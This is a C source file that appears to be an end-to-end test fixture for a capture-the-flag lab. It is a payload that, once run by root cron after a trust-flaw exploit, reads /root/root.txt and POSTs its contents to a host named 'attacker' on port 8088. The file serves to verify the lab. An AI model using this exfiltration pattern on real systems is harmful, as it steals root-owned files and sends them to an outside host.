/*
 * CI proof payload: this is the final player-controlled ELF installed by
 * exploiting the signed-monitor trust flaw. It runs under the real root cron,
 * reads the Root Flag as the resulting root process, and returns it to the
 * isolated attacker so the E2E can compare it with the immutable manifest.
 */
#include <stdio.h>
#include <unistd.h>
#include <string.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>

int main(void) {
    char flag[128] = {0};
    FILE *fp = fopen("/root/root.txt", "r");
    if (!fp) return 2;
    if (!fgets(flag, sizeof(flag), fp)) { fclose(fp); return 3; }
    fclose(fp);
    flag[strcspn(flag, "\r\n")] = 0;

    struct addrinfo hints, *result = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo("attacker", "8088", &hints, &result) != 0) return 4;
    int fd = socket(result->ai_family, result->ai_socktype, result->ai_protocol);
    if (fd < 0) { freeaddrinfo(result); return 5; }
    if (connect(fd, result->ai_addr, result->ai_addrlen) != 0) {
        close(fd); freeaddrinfo(result); return 6;
    }
    freeaddrinfo(result);

    char body[256];
    int body_len = snprintf(body, sizeof(body), "uid=%ld&flag=%s",
                            (long)geteuid(), flag);
    char request[512];
    int request_len = snprintf(request, sizeof(request),
        "POST /root-proof HTTP/1.0\r\nHost: attacker\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: %d\r\nConnection: close\r\n\r\n%s",
        body_len, body);
    if (body_len <= 0 || request_len <= 0 ||
        write(fd, request, (size_t)request_len) != request_len) {
        close(fd); return 7;
    }
    close(fd);
    return 0;
}
